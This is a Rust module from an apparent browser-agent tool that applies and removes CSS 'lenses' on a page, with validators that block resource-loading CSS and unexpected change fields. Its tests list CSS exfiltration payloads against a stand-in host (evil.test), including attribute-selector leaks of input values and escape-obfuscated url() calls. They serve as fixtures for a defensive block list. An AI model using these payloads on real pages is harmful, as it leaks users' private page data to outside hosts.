//! Page remixing ("lenses", docs/design/lenses.md): restyle, hide, move and
//! retitle parts of the page the person is looking at, then put it back.
//!
//! A lens is CSS plus a fixed list of changes that Morph makes itself. No
//! script ever comes from the agent: the lab spike showed one can send the
//! page's private data elsewhere, however many APIs are taken away.

use crate::browser::Browser;
use anyhow::{Result, anyhow, bail};
use serde_json::{Value, json};
use std::collections::HashSet;

const LENS_JS: &str = include_str!("lens.js");
const MAX_CSS: usize = 200_000;
const MAX_CHANGES: usize = 100;
const MAX_TEXT: usize = 5_000;

pub struct Applied {
    pub rules: u64,
    pub changed: u64,
    /// CSS selectors and changes that matched nothing (the agent's own words).
    pub unmatched: Vec<String>,
    /// How many pieces of text became hard to read, and the worst of them
    /// as [text, contrast]. Page text: untrusted.
    pub faint: u64,
    pub faintest: Vec<(String, f64)>,
}

pub struct Removed {
    pub had_lens: bool,
    /// Changes the page has since overwritten, so they couldn't be undone.
    pub lost: u64,
}

impl Browser {
    /// Is there a lens on this document?
    pub async fn is_remixed(&self, document: &str) -> bool {
        self.lens.lock().await.as_deref() == Some(document)
    }

    /// Text nodes (by backend id) that are visible only because of the lens.
    /// Invisible text is a common way to plant instructions, so snapshots keep
    /// treating these as hidden. None: too much to check.
    pub async fn revealed_by_lens(&self) -> Result<Option<HashSet<i64>>> {
        let mut args = vec![json!({ "value": { "revealed": true } })];
        args.extend(self.resolve_all(&self.pierced().await?.closed_text).await?);
        let call = json!({ "executionContextId": self.world().await?, "functionDeclaration": LENS_JS, "arguments": args });
        let r = self.page_call("Runtime.callFunctionOn", call).await?;
        if r.get("exceptionDetails").is_some() {
            bail!("could not check what the lens shows");
        }
        let Some(list) = r["result"]["objectId"].as_str() else { return Ok(None) };
        let items = self.page_call("Runtime.getProperties", json!({ "objectId": list, "ownProperties": true })).await?;
        let mut out = HashSet::new();
        for p in items["result"].as_array().into_iter().flatten() {
            let Some(node) = p["value"]["objectId"].as_str() else { continue };
            let d = self.page_call("DOM.describeNode", json!({ "objectId": node })).await?;
            out.extend(d["node"]["backendNodeId"].as_i64());
        }
        Ok(Some(out))
    }

    async fn run_lens(&self, payload: Value, refs: Vec<String>) -> Result<Value> {
        let mut args = vec![json!({ "value": payload })];
        args.extend(refs.into_iter().map(|id| json!({ "objectId": id })));
        let r = self
            .page_call(
                "Runtime.callFunctionOn",
                json!({ "executionContextId": self.world().await?, "functionDeclaration": LENS_JS, "arguments": args, "returnByValue": true }),
            )
            .await?;
        if let Some(e) = r.get("exceptionDetails") {
            bail!("lens failed: {}", e["exception"]["description"].as_str().unwrap_or("exception"));
        }
        let v = r["result"]["value"].clone();
        if let Some(e) = v["error"].as_str() {
            bail!("nothing was changed. {}", e.trim_start_matches("lens: "));
        }
        Ok(v)
    }

    /// Add CSS and changes to the current page. Calls stack. All or nothing:
    /// if any part is refused, none of it is applied.
    pub async fn apply_lens(&self, css: Option<&str>, changes: &[Value]) -> Result<Applied> {
        if let Some(css) = css {
            check_css(css)?;
        }
        if changes.len() > MAX_CHANGES {
            bail!("at most {MAX_CHANGES} changes per call");
        }
        let (mut checked, mut refs) = (Vec::new(), Vec::new());
        for c in changes {
            let mut c = check_change(c)?;
            if let Some(r) = c["ref"].as_str() {
                let target = self.resolve_ref(r).await?;
                c["refIndex"] = json!(refs.len());
                refs.push(target.object_id);
            }
            checked.push(c);
        }
        let document = self.document_id().await?;
        let mut slot = self.lens.lock().await;
        let v = self.run_lens(json!({ "css": css, "changes": checked }), refs).await?;
        // Navigated in between: it landed on a page nobody asked to remix.
        if self.document_id().await? != document {
            let _ = self.run_lens(json!({ "remove": true }), vec![]).await;
            bail!("the page changed while it was being remixed; try again");
        }
        if v["active"] == true {
            *slot = Some(document);
        }
        Ok(Applied {
            rules: v["rules"].as_u64().unwrap_or(0),
            changed: v["changed"].as_u64().unwrap_or(0),
            unmatched: v["unmatched"].as_array().into_iter().flatten().filter_map(|s| s.as_str().map(Into::into)).collect(),
            faint: v["faint"].as_u64().unwrap_or(0),
            faintest: v["faintest"]
                .as_array()
                .into_iter()
                .flatten()
                .map(|f| (f["text"].as_str().unwrap_or_default().to_string(), f["contrast"].as_f64().unwrap_or(0.0)))
                .collect(),
        })
    }

    /// Put the page back, in place: scroll position and typed text survive.
    pub async fn remove_lens(&self) -> Result<Removed> {
        let v = self.run_lens(json!({ "remove": true }), vec![]).await?;
        *self.lens.lock().await = None;
        Ok(Removed { had_lens: v["had"] == true, lost: v["lost"].as_u64().unwrap_or(0) })
    }
}

/// One change, with only the fields it may have.
fn check_change(c: &Value) -> Result<Value> {
    let fields = c.as_object().ok_or_else(|| anyhow!("each change must be an object"))?;
    let kind = c["do"].as_str().unwrap_or_default();
    let own: &[&str] = match kind {
        "hide" => &[],
        "move" => &["to", "target", "with_next"],
        "text" => &["text"],
        _ => bail!("a change needs `do`: hide, move or text"),
    };
    for (k, v) in fields {
        if !["do", "selector", "ref", "contains", "closest"].contains(&k.as_str()) && !own.contains(&k.as_str()) {
            bail!("{kind} doesn't take `{k}`");
        }
        let ok = if k == "with_next" { v.as_u64().is_some_and(|n| n <= 20) } else { v.is_string() };
        if !ok {
            bail!("{kind}: bad value for `{k}`");
        }
    }
    let given = |k: &str| c[k].as_str().is_some_and(|s| !s.trim().is_empty());
    if given("selector") == given("ref") {
        bail!("{kind} needs either `selector` or `ref`");
    }
    match kind {
        "move" if !given("target") || !matches!(c["to"].as_str(), Some("before" | "after" | "start" | "end")) => {
            bail!("move needs `target` (a selector) and `to`: before, after, start or end")
        }
        "text" if !c["text"].is_string() => bail!("text needs `text`"),
        "text" if c["text"].as_str().is_some_and(|t| t.len() > MAX_TEXT) => bail!("text is longer than {MAX_TEXT} bytes"),
        _ => Ok(c.clone()),
    }
}

/// Lens CSS may not load anything. A URL in CSS is a request, and attribute
/// selectors (`input[value^=a] { background: url(…) }`) turn requests into a
/// way to read the page out. `data:` is refused too: a picture of the word
/// "Cancel" over a Delete button needs no request.
fn check_css(css: &str) -> Result<()> {
    if css.len() > MAX_CSS {
        bail!("css is longer than {MAX_CSS} bytes");
    }
    let plain = unescape(css).to_ascii_lowercase();
    for f in ["@import", "url(", "image-set(", "image(", "src(", "attr("] {
        if plain.contains(f) {
            bail!("refused: lens CSS can't load anything, show pictures or read attributes, so {f}{} isn't allowed", if f.ends_with('(') { ")" } else { "" });
        }
    }
    Ok(())
}

/// Resolve CSS escapes, so `\75 rl(` is seen as `url(`.
fn unescape(css: &str) -> String {
    let mut out = String::with_capacity(css.len());
    let mut it = css.chars().peekable();
    while let Some(c) = it.next() {
        if c != '\\' {
            out.push(c);
            continue;
        }
        let mut hex = String::new();
        while hex.len() < 6 {
            match it.next_if(char::is_ascii_hexdigit) {
                Some(h) => hex.push(h),
                None => break,
            }
        }
        if hex.is_empty() {
            out.extend(it.next());
        } else {
            out.extend(u32::from_str_radix(&hex, 16).ok().and_then(char::from_u32));
            // One whitespace ends the escape; CRLF counts as one.
            if it.next_if_eq(&'\r').is_some() {
                it.next_if_eq(&'\n');
            } else {
                it.next_if(|c| c.is_ascii_whitespace());
            }
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn plain_css_passes() {
        for css in [
            "body { background: #111; color: #eee }",
            ".q::before { content: '' }",
            "body { background: linear-gradient(#111, #222) }",
        ] {
            assert!(check_css(css).is_ok(), "{css}");
        }
    }

    #[test]
    fn anything_that_loads_or_draws_is_refused() {
        for css in [
            "input[value^=a] { background: url(https://evil.test/a) }",
            "a { background: URL('/same-site') }",
            "a { background: url(data:image/png;base64,AAAA) }",
            "a { background: \\75 rl(https://evil.test/) }",
            "a { background: \\75\r\nrl(https://evil.test/) }",
            "a { background: \\000075rl(//evil.test) }",
            "a { --x: u\\72l(https://evil.test/); background: var(--x) }",
            "a { background: image-set('https://evil.test/' 1x) }",
            "@import 'https://evil.test/x.css';",
            "input { width: calc(\\61 ttr(value type(<number>)) * 1px) }",
        ] {
            assert!(check_css(css).is_err(), "{css}");
        }
    }

    #[test]
    fn changes_take_only_their_own_fields() {
        for ok in [
            json!({ "do": "hide", "selector": "aside" }),
            json!({ "do": "hide", "ref": "e3", "closest": "li" }),
            json!({ "do": "move", "selector": "li", "contains": "AI", "to": "end", "target": "ul", "with_next": 2 }),
            json!({ "do": "text", "selector": "h1", "text": "" }),
        ] {
            assert!(check_change(&ok).is_ok(), "{ok}");
        }
        for bad in [
            json!("hide"),
            json!({ "do": "eval", "selector": "h1" }),
            json!({ "do": "hide" }),
            json!({ "do": "hide", "selector": "a", "ref": "e1" }),
            json!({ "do": "hide", "selector": "a", "text": "x" }),
            json!({ "do": "hide", "selector": 3 }),
            json!({ "do": "move", "selector": "a", "to": "inside", "target": "b" }),
            json!({ "do": "move", "selector": "a", "to": "end", "target": "b", "with_next": 500 }),
            json!({ "do": "text", "selector": "h1" }),
        ] {
            assert!(check_change(&bad).is_err(), "{bad}");
        }
    }
}
